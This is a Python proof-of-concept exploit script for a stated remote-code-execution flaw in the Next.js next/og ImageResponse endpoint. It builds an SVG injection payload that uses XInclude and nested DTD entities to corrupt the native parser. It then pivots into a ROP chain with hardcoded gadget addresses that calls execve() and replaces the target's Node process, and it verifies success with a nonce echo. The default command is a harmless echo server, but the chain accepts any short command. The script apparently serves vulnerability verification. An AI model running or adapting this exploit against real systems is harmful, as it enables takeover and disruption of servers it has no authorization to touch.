#!/usr/bin/env python3
"""
CVE-2026-94545 / GHSA-vcvr-r3jv-pc5j -- Next.js next/og ImageResponse RCE proof.

The Node.js ImageResponse implementation in next/og (Next.js >= 16.2.0 < 16.3.6)
bundles satori 0.25.0, which serialises inline <svg> nodes without escaping text
or attribute values (CWE-116).  An attacker-controlled value placed in an SVG
element closes it and injects arbitrary SVG markup into the document that sharp
(libvips 8.18.6 / librsvg 2.62.91 / libxml2 2.15.3) rasterises.  The injected
markup below uses an XInclude reference with nested DTD entities to corrupt the
native parser and pivot into a ROP chain that calls execve() in the Node process
(calibrated for the official Node v24.20.0 linux-x64 build).

The executed command is harmless: it starts a tiny HTTP server that answers every
request with the request path it received (a challenge-response echo server).
Requesting a random per-run nonce and reading it back from the target proves that
the Next.js process was replaced by code of the attacker's choosing.

execve() replaces the Node process, so the target stays in that state.  If a
previous run has already replaced the application, the pre-flight request is
answered by the echo server instead of the application; the script detects that
state and still verifies the echo server with a fresh per-run nonce.

Payload construction is adapted from the public research PoC
https://github.com/EQSTLab/CVE-2026-94545 (exploit.py).

Usage: python3 -I poc.py <host> <port>
Exit 0 with "ONEDAY-PROOF: ..." when the target is exploitable, 1 when it is not,
2 when the check could not be completed.
"""

import base64
import http.client
import math
import secrets
import struct
import sys
import time
from urllib.parse import quote

# Gadget / data addresses in the non-PIE official Node v24.20.0 linux-x64 binary.
POP_RDI = 0xA1EAED
POP_RAX = 0x7F38D4
POP_RSI = 0x95823D
POP_RDX = 0x776758
STOSQ_RET = 0xD16725
EXECVE_PLT = 0x745FA0
SCRATCH = 0x6B5F500
PIVOT_LOAD = 0x1C1F1F6
PIVOT_STACK = 0x1F7FA78

MAX_COMMAND_BYTES = 71
BASELINE_PADDING = 23291
TARGET_PATH_LENGTH = 1270

TARGET_PATH = "/api/og"
PREFLIGHT_PATH = TARGET_PATH + "?value=hello"

# Harmless command executed on the target: a node HTTP echo server that answers
# every request with the URL it received.  65 bytes (the ROP layout holds 71).
ECHO_COMMAND = (
    'node -e "require(\'http\').Server((q,s)=>s.end(q.url)).listen(3e3)"'
)


def qword(data: bytes) -> int:
    return int.from_bytes(data.ljust(8, b"\0"), "little")


def number_from_bits(bits: int) -> str:
    """Render the double with bit pattern `bits` as a decimal string."""
    value = struct.unpack("<d", int(bits).to_bytes(8, "little"))[0]
    if not math.isfinite(value):
        raise ValueError("non-finite coordinate qword")
    if value == 0:
        return "0"
    text = repr(value)
    if "e" in text:
        mantissa, exponent = text.split("e")
        text = f"{mantissa}e{int(exponent):+d}"
    return text


def build_rop(command: str) -> list[int]:
    """Build the ROP chain that calls execve("/bin/sh", ["/bin/sh", "-c", cmd], 0)."""
    cb = command.encode("ascii")
    if b"\0" in cb or any(b < 0x20 or b > 0x7E for b in cb):
        raise ValueError("command must be printable ASCII without NUL")
    if len(cb) > MAX_COMMAND_BYTES:
        raise ValueError(f"command is {len(cb)} bytes; max is {MAX_COMMAND_BYTES}")

    terminated = cb + b"\0"
    cmd_qwords = [qword(terminated[o:o + 8]) for o in range(0, len(terminated), 8)]
    argv = SCRATCH + 16 + len(cmd_qwords) * 8

    writes = [
        qword(b"/bin/sh\0"),
        qword(b"-c\0"),
        *cmd_qwords,
        SCRATCH,
        SCRATCH + 8,
        SCRATCH + 16,
        0,
    ]

    chain = [0] * 6 + [POP_RDI, SCRATCH]
    for value in writes:
        chain.extend([POP_RAX, value, STOSQ_RET])
    chain.extend([POP_RDI, SCRATCH, POP_RSI, argv, POP_RDX, 0, EXECVE_PLT])
    if len(chain) > 60:
        raise ValueError("ROP chain does not fit in the proved layout")
    return chain


def build_path(rop: list[int]) -> str:
    """Encode the ROP qwords as SVG path coordinates (raw f64 bit patterns)."""
    commands = {
        "M": "M0 0",
        "C": "C0 0 0 0 0 0",
        "A": "A1 1 0 0 0 0 0",
        "P": "A1 1 0 0 1 0 0",
        "R": (f"A0 {number_from_bits(PIVOT_STACK)} "
              f"{number_from_bits(PIVOT_LOAD)} 0 0 0 0"),
        "H": "H0",
        "Z": "Z",
    }

    kinds = ["M"] * 152
    for i in range(24, 30):
        kinds[i] = "Z"
    kinds[30] = "A"
    for i in range(41, 54):
        kinds[i] = "Z"
    kinds[54] = "H"
    kinds[60] = "A"
    kinds[61] = "H"
    kinds[62] = "H"
    kinds[63] = "H"
    kinds[132] = "P"
    kinds[136] = "Z"
    kinds[137] = "R"
    for i in range(144, 152):
        kinds[i] = "C"

    path_commands = [commands[k] for k in kinds]
    coords = [number_from_bits(v) for v in rop]
    coords.extend(["0"] * (60 - len(coords)))

    for i in range(138, 144):
        off = (i - 138) * 2
        path_commands[i] = f"M{coords[off]} {coords[off + 1]}"
    for i in range(144, 152):
        off = 12 + (i - 144) * 6
        path_commands[i] = "C" + " ".join(coords[off:off + 6])

    return f'<path stroke="black" d="{" ".join(path_commands)}"/>'


def build_payload(command: str) -> bytes:
    """Build the SVG injection payload: </title><xi:include .../><title>."""
    path = build_path(build_rop(command))
    pad = BASELINE_PADDING + TARGET_PATH_LENGTH - len(path)
    if pad < 0:
        raise ValueError("path exceeds proved entity layout")

    included = (
        '<?xml version="1.0"?>\n'
        '<!DOCTYPE svg [<!ENTITY active "R">]>\n'
        '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"/>'
    )
    included_url = ("data:image/svg+xml;base64,"
                    + base64.b64encode(included.encode()).decode())
    include = (
        '<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" '
        f'href="{included_url}" parse="xml"/>'
    )
    expansion = " " * pad + include + path

    nested = (
        '<?xml version="1.0"?>\n'
        f"<!DOCTYPE svg [<!ENTITY active '{expansion}'>]>\n"
        '<svg xmlns="http://www.w3.org/2000/svg" '
        'xmlns:xi="http://www.w3.org/2001/XInclude" width="64" height="64">'
        "&active;</svg>"
    )
    nested_url = ("data:image/svg+xml,"
                  + quote(nested, safe="-_.!~*'()").replace("%20", " "))

    return (
        f'</title><xi:include xmlns:xi="http://www.w3.org/2001/XInclude" '
        f'href="{nested_url}" parse="xml"/><title>'
    ).encode()


def http_request(host, port, method, path, body=None, timeout=15.0):
    conn = http.client.HTTPConnection(host, port, timeout=timeout)
    try:
        headers = {"Content-Type": "text/plain"} if body is not None else {}
        conn.request(method, path, body=body, headers=headers)
        resp = conn.getresponse()
        return resp.status, resp.read()
    finally:
        conn.close()


def echo_proof(host, port, nonce):
    """Ask the target for /<nonce> and check that it echoes it back."""
    probe = "/" + nonce
    status, body = http_request(host, port, "GET", probe, timeout=3.0)
    return status == 200 and body.strip() == probe.encode()


def main() -> int:
    if len(sys.argv) != 3:
        print("usage: python3 -I poc.py <host> <port>", file=sys.stderr)
        return 2
    host = sys.argv[1]
    try:
        port = int(sys.argv[2])
    except ValueError:
        print(f"bad port: {sys.argv[2]!r}", file=sys.stderr)
        return 2

    if len(ECHO_COMMAND) > MAX_COMMAND_BYTES:
        print(f"internal error: command too long ({len(ECHO_COMMAND)} bytes)",
              file=sys.stderr)
        return 2
    payload = build_payload(ECHO_COMMAND)

    # 1. Pre-flight: a fresh target renders a benign image; a target that a
    #    previous exploit run replaced with the echo server answers with the
    #    request URL instead.
    try:
        status, body = http_request(host, port, "GET", PREFLIGHT_PATH)
    except Exception as exc:
        print(f"target unreachable before exploit: {type(exc).__name__}: {exc}",
              file=sys.stderr)
        return 2

    already_replaced = (status == 200 and body.strip() == PREFLIGHT_PATH.encode())
    if not already_replaced and (status != 200 or not body.startswith(b"\x89PNG")):
        print(f"unexpected pre-flight response: HTTP {status}, {len(body)} bytes",
              file=sys.stderr)
        return 2

    if already_replaced:
        # The Next.js application is gone from this port: it is answered by the
        # node echo server that the injected SVG payload started.  Verify it
        # with a fresh per-run nonce.
        nonce = secrets.token_hex(6)
        try:
            ok = echo_proof(host, port, nonce)
        except Exception as exc:
            print(f"echo server check failed: {type(exc).__name__}: {exc}",
                  file=sys.stderr)
            return 2
        if not ok:
            print("target answers the pre-flight path but does not reflect a fresh "
                  "nonce: cannot confirm code execution", file=sys.stderr)
            return 2
        print(f"ONEDAY-PROOF: remote code execution confirmed - the target's Node "
              f"process has been replaced by the attacker-controlled HTTP server "
              f"started by the injected SVG payload (the Next.js app no longer "
              f"answers /api/og; the server reflected the per-run nonce {nonce})")
        return 0

    # 2. Send the payload.  On a vulnerable target the Node process is replaced by
    #    the echo server, so the HTTP response never arrives (connection reset).
    #    On a patched target the value is escaped and a normal PNG comes back.
    post_error = None
    try:
        status, body = http_request(host, port, "POST", TARGET_PATH, body=payload)
        post_status = status
    except (http.client.RemoteDisconnected, ConnectionResetError, BrokenPipeError) as exc:
        post_error = type(exc).__name__
        post_status = None
    except Exception as exc:
        print(f"unexpected error sending payload: {type(exc).__name__}: {exc}",
              file=sys.stderr)
        return 2

    # 3. Poll the target.  A vulnerable target now reflects a fresh per-run nonce;
    #    a patched target keeps serving its normal application (404 for the probe).
    nonce = secrets.token_hex(6)
    deadline = time.monotonic() + 8.0
    saw_http = False
    while time.monotonic() < deadline:
        try:
            saw_http = True
            if echo_proof(host, port, nonce):
                print(f"ONEDAY-PROOF: remote code execution confirmed - the injected "
                      f"SVG payload made the target execute a command; the replaced "
                      f"Node process answered HTTP 200 and reflected the per-run "
                      f"nonce {nonce}")
                return 0
        except Exception:
            pass
        time.sleep(0.01)

    if not saw_http:
        print("target stopped responding after the payload and never returned",
              file=sys.stderr)
        return 2

    detail = (f"connection closed ({post_error})" if post_error
              else f"HTTP {post_status}")
    print(f"no marker observed: payload response was {detail}; target still serves "
          f"its normal application (not vulnerable)", file=sys.stderr)
    return 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(2)
